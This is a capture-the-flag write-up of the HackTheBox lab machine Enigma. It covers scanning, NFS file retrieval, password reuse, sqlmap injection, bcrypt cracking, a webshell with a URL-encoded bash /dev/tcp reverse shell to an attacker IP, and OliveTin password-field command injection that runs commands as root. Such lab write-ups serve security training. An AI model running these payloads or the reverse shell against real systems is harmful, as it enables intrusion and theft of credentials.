---
title: Enigma
machine: Enigma
date: 2026-06-28
category: [HackTheBox, Linux]
tags: [CVE, Web, NFS, Default-Credential]
difficulty: Easy
platform: HackTheBox
os: Linux
summary: Enigma is an easy rated box on Hack The Box
machine_url: https://app.hackthebox.com/machines/Enigma
achievement: https://labs.hackthebox.com/achievement/machine/1737280/915
pinned: true
---

# Active Reconnaissance
### Nmap scan
```bash
# Nmap 7.99 scan initiated Sun Jun 28 08:24:32 2026 as: /usr/lib/nmap/nmap --privileged -sVC -vv -p- -T4 -oN nmap-full 10.129.4.251
Nmap scan report for 10.129.4.251
Host is up, received echo-reply ttl 63 (0.18s latency).
Scanned at 2026-06-28 08:24:37 +07 for 506s
Not shown: 65522 closed tcp ports (reset)
PORT      STATE SERVICE  REASON         VERSION
22/tcp    open  ssh      syn-ack ttl 63 OpenSSH 9.6p1 Ubuntu 3ubuntu13.16 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 0c:4b:d2:76:ab:10:06:92:05:dc:f7:55:94:7f:18:df (ECDSA)
| ecdsa-sha2-nistp256 AAAAE2VjZHNhLXNoYTItbmlzdHAyNTYAAAAIbmlzdHAyNTYAAABBBN9Ju3bTZsFozwXY1B2KIlEY4BA+RcNM57w4C5EjOw1QegUUyCJoO4TVOKfzy/9kd3WrPEj/FYKT2agja9/PM44=
|   256 2d:6d:4a:4c:ee:2e:11:b6:c8:90:e6:83:e9:df:38:b0 (ED25519)
|_ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIH9qI0OvMyp03dAGXR0UPdxw7hjSwMR773Yb9Sne+7vD
80/tcp    open  http     syn-ack ttl 63 nginx 1.24.0 (Ubuntu)
|_http-server-header: nginx/1.24.0 (Ubuntu)
| http-methods: 
|_  Supported Methods: GET HEAD POST OPTIONS
|_http-title: Did not follow redirect to http://enigma.htb/
110/tcp   open  pop3     syn-ack ttl 63 Dovecot pop3d
|_pop3-capabilities: SASL TOP STLS AUTH-RESP-CODE RESP-CODES CAPA PIPELINING UIDL
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Issuer: commonName=enigma
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-02-18T20:33:33
| Not valid after:  2036-02-16T20:33:33
| MD5:     8361 ca20 2e4e dff6 6e90 1445 7458 9fc3
| SHA-1:   9f91 b6ed 85b4 517c 0421 c62e 167d 5631 daa6 5a40
| SHA-256: 98a8 1f62 b59c 832a 162e 2394 9e41 1e08 46a0 f7c1 529f afcb ea15 eea5 ef52 bb70
| -----BEGIN CERTIFICATE-----
| MIIC7zCCAdegAwIBAgIUDIVPMnvnZ7MqOX9P3XD6FaMUGLYwDQYJKoZIhvcNAQEL
| BQAwETEPMA0GA1UEAwwGZW5pZ21hMB4XDTI2MDIxODIwMzMzM1oXDTM2MDIxNjIw
| MzMzM1owETEPMA0GA1UEAwwGZW5pZ21hMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A
| MIIBCgKCAQEAkSnxU+24XgWM3KXxLy4mCk7AclfQyAQlcr8Gm7L3E3gdkF74wSZy
| i00pixUHKlKqrPQwSpNqsWMqi1ggBZQzd2jBRKzpQQflMUzI8uoUjkBlaFqKCli5
| cJgyL/WcOylWDTdBXeIyBUBDN1duzVa/BDTV83inPH+Fs5rpesSJ/Jwsv4432dtb
| SGAe6YuR4PIpgI33GvPoW3uSfE/yMGffwRf0RONTcsbsNC8reb3XKqa9eNfrmYb3
| S9/L/3dK04fZRU1gk4vRt0xY60VSgQXJqQwfsTUxcNqwYL0bZ0u5bEfV6ITwNO5F
| DZ11EkqkJCFx6pVgWRmnfC0XNMi5IHW3mwIDAQABoz8wPTAJBgNVHRMEAjAAMBEG
| A1UdEQQKMAiCBmVuaWdtYTAdBgNVHQ4EFgQUHA8z2wPX5Qj2TV6SafL8f2LRoDsw
| DQYJKoZIhvcNAQELBQADggEBADr3VEq/+YzDltVRbBvjGeCCm2A2+5nAniEJE/oA
| CkQDVHgYrMH/7L0z0kocq0e54Mk+iRRPKjP4bF4FhG2syeaE2o1aqH6C3GIoBvRZ
| 79XCkgxf5XDlECId1en+KS+iX2ssSmFWEU7l9+OnIRY1QA91OekD2OznIfAeXjaw
| O4SWzae1MrGM0venQ1RugTWa9JoL6G2BUtqIGDyw3QRxmx3HKStMtfHqdq2vzFjA
| LsK4A5j7mMDujaq55Nsc4/Su0ShQKPW3A1X7C1Y9c492g9Z0R5GL17CrmYJIVPX2
| +LC3TWgrRUQ6i5qZ7/9jU198FGNUlRGQi304f+XlxhVqTHI=
|_-----END CERTIFICATE-----
111/tcp   open  rpcbind  syn-ack ttl 63 2-4 (RPC #100000)
| rpcinfo: 
|   program version    port/proto  service
|   100000  2,3,4        111/tcp   rpcbind
|   100000  2,3,4        111/udp   rpcbind
|   100000  3,4          111/tcp6  rpcbind
|   100000  3,4          111/udp6  rpcbind
|   100003  3,4         2049/tcp   nfs
|   100003  3,4         2049/tcp6  nfs
|   100005  1,2,3      36399/tcp6  mountd
|   100005  1,2,3      50192/udp   mountd
|   100005  1,2,3      58341/tcp   mountd
|   100005  1,2,3      60324/udp6  mountd
|   100021  1,3,4      36992/udp   nlockmgr
|   100021  1,3,4      44429/tcp   nlockmgr
|   100021  1,3,4      44825/tcp6  nlockmgr
|   100021  1,3,4      46860/udp6  nlockmgr
|   100024  1          46025/udp6  status
|   100024  1          51133/tcp   status
|   100024  1          56364/udp   status
|   100024  1          57337/tcp6  status
|   100227  3           2049/tcp   nfs_acl
|_  100227  3           2049/tcp6  nfs_acl
143/tcp   open  imap     syn-ack ttl 63 Dovecot imapd (Ubuntu)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Issuer: commonName=enigma
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-02-18T20:33:33
| Not valid after:  2036-02-16T20:33:33
| MD5:     8361 ca20 2e4e dff6 6e90 1445 7458 9fc3
| SHA-1:   9f91 b6ed 85b4 517c 0421 c62e 167d 5631 daa6 5a40
| SHA-256: 98a8 1f62 b59c 832a 162e 2394 9e41 1e08 46a0 f7c1 529f afcb ea15 eea5 ef52 bb70
| -----BEGIN CERTIFICATE-----
| MIIC7zCCAdegAwIBAgIUDIVPMnvnZ7MqOX9P3XD6FaMUGLYwDQYJKoZIhvcNAQEL
| BQAwETEPMA0GA1UEAwwGZW5pZ21hMB4XDTI2MDIxODIwMzMzM1oXDTM2MDIxNjIw
| MzMzM1owETEPMA0GA1UEAwwGZW5pZ21hMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A
| MIIBCgKCAQEAkSnxU+24XgWM3KXxLy4mCk7AclfQyAQlcr8Gm7L3E3gdkF74wSZy
| i00pixUHKlKqrPQwSpNqsWMqi1ggBZQzd2jBRKzpQQflMUzI8uoUjkBlaFqKCli5
| cJgyL/WcOylWDTdBXeIyBUBDN1duzVa/BDTV83inPH+Fs5rpesSJ/Jwsv4432dtb
| SGAe6YuR4PIpgI33GvPoW3uSfE/yMGffwRf0RONTcsbsNC8reb3XKqa9eNfrmYb3
| S9/L/3dK04fZRU1gk4vRt0xY60VSgQXJqQwfsTUxcNqwYL0bZ0u5bEfV6ITwNO5F
| DZ11EkqkJCFx6pVgWRmnfC0XNMi5IHW3mwIDAQABoz8wPTAJBgNVHRMEAjAAMBEG
| A1UdEQQKMAiCBmVuaWdtYTAdBgNVHQ4EFgQUHA8z2wPX5Qj2TV6SafL8f2LRoDsw
| DQYJKoZIhvcNAQELBQADggEBADr3VEq/+YzDltVRbBvjGeCCm2A2+5nAniEJE/oA
| CkQDVHgYrMH/7L0z0kocq0e54Mk+iRRPKjP4bF4FhG2syeaE2o1aqH6C3GIoBvRZ
| 79XCkgxf5XDlECId1en+KS+iX2ssSmFWEU7l9+OnIRY1QA91OekD2OznIfAeXjaw
| O4SWzae1MrGM0venQ1RugTWa9JoL6G2BUtqIGDyw3QRxmx3HKStMtfHqdq2vzFjA
| LsK4A5j7mMDujaq55Nsc4/Su0ShQKPW3A1X7C1Y9c492g9Z0R5GL17CrmYJIVPX2
| +LC3TWgrRUQ6i5qZ7/9jU198FGNUlRGQi304f+XlxhVqTHI=
|_-----END CERTIFICATE-----
|_imap-capabilities: IMAP4rev1 more listed capabilities LITERAL+ post-login have STARTTLS Pre-login SASL-IR LOGIN-REFERRALS OK LOGINDISABLEDA0001 ID IDLE ENABLE
993/tcp   open  ssl/imap syn-ack ttl 63 Dovecot imapd (Ubuntu)
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Issuer: commonName=enigma
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-02-18T20:33:33
| Not valid after:  2036-02-16T20:33:33
| MD5:     8361 ca20 2e4e dff6 6e90 1445 7458 9fc3
| SHA-1:   9f91 b6ed 85b4 517c 0421 c62e 167d 5631 daa6 5a40
| SHA-256: 98a8 1f62 b59c 832a 162e 2394 9e41 1e08 46a0 f7c1 529f afcb ea15 eea5 ef52 bb70
| -----BEGIN CERTIFICATE-----
| MIIC7zCCAdegAwIBAgIUDIVPMnvnZ7MqOX9P3XD6FaMUGLYwDQYJKoZIhvcNAQEL
| BQAwETEPMA0GA1UEAwwGZW5pZ21hMB4XDTI2MDIxODIwMzMzM1oXDTM2MDIxNjIw
| MzMzM1owETEPMA0GA1UEAwwGZW5pZ21hMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A
| MIIBCgKCAQEAkSnxU+24XgWM3KXxLy4mCk7AclfQyAQlcr8Gm7L3E3gdkF74wSZy
| i00pixUHKlKqrPQwSpNqsWMqi1ggBZQzd2jBRKzpQQflMUzI8uoUjkBlaFqKCli5
| cJgyL/WcOylWDTdBXeIyBUBDN1duzVa/BDTV83inPH+Fs5rpesSJ/Jwsv4432dtb
| SGAe6YuR4PIpgI33GvPoW3uSfE/yMGffwRf0RONTcsbsNC8reb3XKqa9eNfrmYb3
| S9/L/3dK04fZRU1gk4vRt0xY60VSgQXJqQwfsTUxcNqwYL0bZ0u5bEfV6ITwNO5F
| DZ11EkqkJCFx6pVgWRmnfC0XNMi5IHW3mwIDAQABoz8wPTAJBgNVHRMEAjAAMBEG
| A1UdEQQKMAiCBmVuaWdtYTAdBgNVHQ4EFgQUHA8z2wPX5Qj2TV6SafL8f2LRoDsw
| DQYJKoZIhvcNAQELBQADggEBADr3VEq/+YzDltVRbBvjGeCCm2A2+5nAniEJE/oA
| CkQDVHgYrMH/7L0z0kocq0e54Mk+iRRPKjP4bF4FhG2syeaE2o1aqH6C3GIoBvRZ
| 79XCkgxf5XDlECId1en+KS+iX2ssSmFWEU7l9+OnIRY1QA91OekD2OznIfAeXjaw
| O4SWzae1MrGM0venQ1RugTWa9JoL6G2BUtqIGDyw3QRxmx3HKStMtfHqdq2vzFjA
| LsK4A5j7mMDujaq55Nsc4/Su0ShQKPW3A1X7C1Y9c492g9Z0R5GL17CrmYJIVPX2
| +LC3TWgrRUQ6i5qZ7/9jU198FGNUlRGQi304f+XlxhVqTHI=
|_-----END CERTIFICATE-----
|_imap-capabilities: IMAP4rev1 more capabilities LITERAL+ post-login have OK listed SASL-IR LOGIN-REFERRALS Pre-login ID AUTH=PLAINA0001 IDLE ENABLE
|_ssl-date: TLS randomness does not represent time
995/tcp   open  ssl/pop3 syn-ack ttl 63 Dovecot pop3d
| ssl-cert: Subject: commonName=enigma
| Subject Alternative Name: DNS:enigma
| Issuer: commonName=enigma
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-02-18T20:33:33
| Not valid after:  2036-02-16T20:33:33
| MD5:     8361 ca20 2e4e dff6 6e90 1445 7458 9fc3
| SHA-1:   9f91 b6ed 85b4 517c 0421 c62e 167d 5631 daa6 5a40
| SHA-256: 98a8 1f62 b59c 832a 162e 2394 9e41 1e08 46a0 f7c1 529f afcb ea15 eea5 ef52 bb70
| -----BEGIN CERTIFICATE-----
| MIIC7zCCAdegAwIBAgIUDIVPMnvnZ7MqOX9P3XD6FaMUGLYwDQYJKoZIhvcNAQEL
| BQAwETEPMA0GA1UEAwwGZW5pZ21hMB4XDTI2MDIxODIwMzMzM1oXDTM2MDIxNjIw
| MzMzM1owETEPMA0GA1UEAwwGZW5pZ21hMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8A
| MIIBCgKCAQEAkSnxU+24XgWM3KXxLy4mCk7AclfQyAQlcr8Gm7L3E3gdkF74wSZy
| i00pixUHKlKqrPQwSpNqsWMqi1ggBZQzd2jBRKzpQQflMUzI8uoUjkBlaFqKCli5
| cJgyL/WcOylWDTdBXeIyBUBDN1duzVa/BDTV83inPH+Fs5rpesSJ/Jwsv4432dtb
| SGAe6YuR4PIpgI33GvPoW3uSfE/yMGffwRf0RONTcsbsNC8reb3XKqa9eNfrmYb3
| S9/L/3dK04fZRU1gk4vRt0xY60VSgQXJqQwfsTUxcNqwYL0bZ0u5bEfV6ITwNO5F
| DZ11EkqkJCFx6pVgWRmnfC0XNMi5IHW3mwIDAQABoz8wPTAJBgNVHRMEAjAAMBEG
| A1UdEQQKMAiCBmVuaWdtYTAdBgNVHQ4EFgQUHA8z2wPX5Qj2TV6SafL8f2LRoDsw
| DQYJKoZIhvcNAQELBQADggEBADr3VEq/+YzDltVRbBvjGeCCm2A2+5nAniEJE/oA
| CkQDVHgYrMH/7L0z0kocq0e54Mk+iRRPKjP4bF4FhG2syeaE2o1aqH6C3GIoBvRZ
| 79XCkgxf5XDlECId1en+KS+iX2ssSmFWEU7l9+OnIRY1QA91OekD2OznIfAeXjaw
| O4SWzae1MrGM0venQ1RugTWa9JoL6G2BUtqIGDyw3QRxmx3HKStMtfHqdq2vzFjA
| LsK4A5j7mMDujaq55Nsc4/Su0ShQKPW3A1X7C1Y9c492g9Z0R5GL17CrmYJIVPX2
| +LC3TWgrRUQ6i5qZ7/9jU198FGNUlRGQi304f+XlxhVqTHI=
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
|_pop3-capabilities: USER TOP SASL(PLAIN) AUTH-RESP-CODE RESP-CODES CAPA PIPELINING UIDL
2049/tcp  open  nfs_acl  syn-ack ttl 63 3 (RPC #100227)
36901/tcp open  mountd   syn-ack ttl 63 1-3 (RPC #100005)
44429/tcp open  nlockmgr syn-ack ttl 63 1-4 (RPC #100021)
51133/tcp open  status   syn-ack ttl 63 1 (RPC #100024)
58341/tcp open  mountd   syn-ack ttl 63 1-3 (RPC #100005)
59589/tcp open  mountd   syn-ack ttl 63 1-3 (RPC #100005)
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Read data files from: /usr/share/nmap
Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
# Nmap done at Sun Jun 28 08:33:04 2026 -- 1 IP address (1 host up) scanned in 511.42 seconds
```
- TCP/22: SSH
- TCP/80: nginx 1.24.0 (Ubuntu)
- TCP/110, TCP/995: POP3/POP3s Dovecot
- TCP/143, TCP/993: IMAP/IMAPs Dovecot
- TCP/111: rpcbind
### Vhost enumeration
```bash
└─$ ffuf -u http://enigma.htb -w /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt -H "Host:FUZZ.enigma.htb" -fs 154 | tee ffuf-vhost  

        /'___\  /'___\           /'___\       
       /\ \__/ /\ \__/  __  __  /\ \__/       
       \ \ ,__\\ \ ,__\/\ \/\ \ \ \ ,__\      
        \ \ \_/ \ \ \_/\ \ \_\ \ \ \ \_/      
         \ \_\   \ \_\  \ \____/  \ \_\       
          \/_/    \/_/   \/___/    \/_/       

       v2.1.0-dev
________________________________________________

 :: Method           : GET
 :: URL              : http://enigma.htb
 :: Wordlist         : FUZZ: /usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-110000.txt
 :: Header           : Host: FUZZ.enigma.htb
 :: Follow redirects : false
 :: Calibration      : false
 :: Timeout          : 10
 :: Threads          : 40
 :: Matcher          : Response status: 200-299,301,302,307,401,403,405,500
 :: Filter           : Response size: 154
________________________________________________

mail001                 [Status: 200, Size: 5327, Words: 366, Lines: 97, Duration: 378ms]
```
Reveals a Roundcube webmail
### NFS share enumeration
By checking shares on the machine, I've found a nfs share:
```bash
└─$ nxc nfs 10.129.4.251 --ls /srv/nfs/onboarding 
NFS         10.129.4.251    58341  10.129.4.251     [*] Supported NFS versions: (3, 4) (root escape:True)
NFS         10.129.4.251    58341  10.129.4.251     [+] Successful escape on share: /srv/nfs/onboarding
NFS         10.129.4.251    58341  10.129.4.251     UID        Perms  File Size     File Path
NFS         10.129.4.251    58341  10.129.4.251     ---        -----  ---------     ---------
NFS         10.129.4.251    58341  10.129.4.251     0          dr--   4.0KB         /srv/nfs/onboarding/.
NFS         10.129.4.251    58341  10.129.4.251     0          dr--   4.0KB         /srv/nfs/onboarding/..
NFS         10.129.4.251    58341  10.129.4.251     0          -r--   1.7KB         /srv/nfs/onboarding/New_Employee_Access.pdf
```
Get that pdf file to check
```bash
└─$ nxc nfs 10.129.4.251 --get-file /srv/nfs/onboarding/New_Employee_Access.pdf NewEmployeeAccess.pdf
NFS         10.129.4.251    58341  10.129.4.251     [*] Supported NFS versions: (3, 4) (root escape:True)
NFS         10.129.4.251    58341  10.129.4.251     [*] Downloading /srv/nfs/onboarding/New_Employee_Access.pdf to NewEmployeeAccess.pdf
NFS         10.129.4.251    58341  10.129.4.251     File successfully downloaded from /srv/nfs/onboarding/New_Employee_Access.pdf to NewEmployeeAccess.pdf
```
The pdf reveals credentials for new employee kevin: `kevin:Enigma2024!` to access the found webmail.
Access the webmail as `kevin` and see a mail from sarah@enigma.htb about onboarding steps for new employee.
Since the `Enigma2024!` is the default password for new employee, I tried it against `sarah` if she changed her password.
got access to sarah's mailbox.
Found another vhost: `support_001.enigma.htb` and its corresponding admin credential: `admin:Ne3s4rtars78s`.
`support_001.enigma.htb` is running an instance of OpenSTAManager version 2.9.8.
# Getting Foothold
A brief search for known vulnerabilities against current OpenSTAManager shows two potential CVE:
## [CVE-2025-69213](https://radar.cloudflare.com/zero-wire/cves/CVE-2025-69213)
Exploit the sql injection vulnerability to dump entire database:
```bash
sqlmap -u 'http://support_001.enigma.htb/ajax_complete.php?op=get_sedi&idanagrafica=haha' \
--cookie='PHPSESSID=em77dk1kko5oa19d3sn5j7hd95' --level=3 --dump
```
Dumping the zz_users table:
```bash
cat zz_users.csv                                                                                                                   
id,idgruppo,idanagrafica,image_file_id,email,enabled,password,username,options,created_at,updated_at,reset_token                       
1,1,1,NULL,admin@enigma.htb,1,$2y$10$rTJVUNyGGKPlhw2cFdf5AeDHVMhnIChddcHx2XxVLMQS2KsuSz4Pu,admin,<blank>,2026-02-18 19:26:52,2026-02-18
 19:26:52,NULL                                                                                                                         
2,5,1,NULL,haris@enigma.htb,1,$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC,haris,<blank>,2026-02-18 20:58:28,2026-05-26
 11:07:03,NULL
```
aside from the admin credential, I've found the password for user haris.
I can attempt to crack this hash with hashcat with bcrypt mode:
```bash
hashcat haris.hash /usr/share/wordlists/rockyou.txt -m 3200

$2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNphrsZDr6eC:bestfriends
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 3200 (bcrypt $2*$, Blowfish (Unix))
Hash.Target......: $2y$10$WHf1T79sxjsZongUKT2jGeexTkvihBQyCZeoYXmObiNp...ZDr6eC
Time.Started.....: Sun Jun 28 10:59:02 2026 (11 secs)
Time.Estimated...: Sun Jun 28 10:59:13 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-72 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:       62 H/s (9.45ms) @ Accel:4 Loops:32 Thr:1 Vec:1
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 672/14344385 (0.00%)
Rejected.........: 0/672 (0.00%)
Restore.Point....: 656/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:992-1024
Candidate.Engine.: Device Generator
Candidates.#01...: bettyboop -> kelly
Hardware.Mon.#01.: Util: 89%
```
So successfully cracked the password for `haris:bestfriends`.

## [CVE-2025-69212](https://github.com/advisories/GHSA-25fp-8w8p-mx36).
By uploading a malicious zip file containing a `.p7m` file with malicious name, the feature is vulnerable to OS command injection.
Exploit this uploaded webshell to gain a reverse shell:
`http://support_001.enigma.htb/files/SHELL.php?c=%2Fbin%2Fbash%20-c%20%27bash%20-i%20%3E%26%20%2Fdev%2Ftcp%2F10.10.15.97%2F44444%200%3E%261%27`
It's the url encoded for `/bin/bash -c 'bash -i >& /tcp/IP/PORT 0>&1'`
Then got the reverse shell as www-data.
```bash
www-data@enigma:~/html/openstamanager$ cat /etc/passwd | grep sh
cat /etc/passwd | grep sh
root:x:0:0:root:/root:/bin/bash
fwupd-refresh:x:989:989:Firmware update daemon:/var/lib/fwupd:/usr/sbin/nologin
sshd:x:109:65534::/run/sshd:/usr/sbin/nologin
haris:x:1000:1000:,,,:/home/haris:/bin/bash
www-data@enigma:~/html/openstamanager$ su haris
su haris
Password: bestfriends

whoami
haris
```
Okay so with the found credentials for haris, I was able to get the shell as haris.
Since SSH only allow public key authentication. I created `.ssh/authorized_keys` in haris's home directory
and inject my public key. They I was able to ssh into the machine as haris.

# Privilege Escalation
Enumerating internal services, I found an OliveTin instance running on port 1337.
Checking its configuration at `/etc/OliveTin/config.yaml`:
```bash
<snip>

- title: Backup Database                                                                                                             
    id: backup_database                                                                                                                
    icon: "⛁"                                                                                                                          
    shell: "mysqldump -u {{ db_user }} -p'{{ db_pass }}' {{ db_name }} > /opt/backups/backup.sql"                                      
    popupOnStart: execution-dialog                                                                                                     
    arguments:                                                                                                                         
      - name: db_user                                                                                                                  
        type: ascii_identifier                                                                                                         
        default: backup_svc                                                                                                            
      - name: db_pass                                                                                                                  
        type: password                                                                                                                 
      - name: db_name                                                                                                                  
        type: ascii_identifier                                                                                                         
        default: production

<snip>

# This setting effectively enables or disables guests.                                                                                 
# If set to "true", then users will have to login to do anything.
authRequireGuestsToLogin: false

<snip>

# Security - Access Control

# Policies affect the whole app (eg: ability to view the log list).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPolicy:
  showDiagnostics: true
  showLogList: true

# Permissions affect actions (eg: ability to view a specific log).
# Docs: https://docs.olivetin.app/security/acl.html
defaultPermissions:
  view: true
  exec: true
  logs: true

# OliveTin uses access control lists to match up policy and permissions to users.
# Docs: https://docs.olivetin.app/security/acl.html
accessControlLists:
  - name: admin_acl
    matchUsergroups: ["admins"]
    policy:
      showDiagnostics: true
    permissions:
      view: true
      exec: true
      logs: true
```
The OliveTin is at version 3000.10.0
## [CVE-2026-27626](https://radar.cloudflare.com/zero-wire/cves/CVE-2026-27626)
So there are two things worth noticing in the configuration that leads to the running OliveTin being vulnerable to the CVE is that the `authRequireGuestsToLogin` is set to false and the `defaultPermissions` of `exec` is set to true, which allows unauthenticated users to be able to
execute given commands.
The CVE is about the parameters of type `password` is not being sanitized and passed directly into the command execution, which leads to OS command injection.
So noticed that the instance having a Backup Database ultility that requires credentials. I were able to exploit this vulnerability to execute commands as root.
```bash
exit status 2

Usage: mysqldump [OPTIONS] database [tables]
OR     mysqldump [OPTIONS] --databases [OPTIONS] DB1 [DB2 DB3...]
OR     mysqldump [OPTIONS] --all-databases [OPTIONS]
For more options, use mysqldump --help
uid=0(root) gid=0(root) groups=0(root)
sh: 1: cannot create /opt/backups/backup.sql: Directory nonexistent
```
Result when I passed `';id ;echo'` as the password. This confirm the command execution vulnerability.
then use `' cat /root/root.txt; echo '` to read the content of the flag.
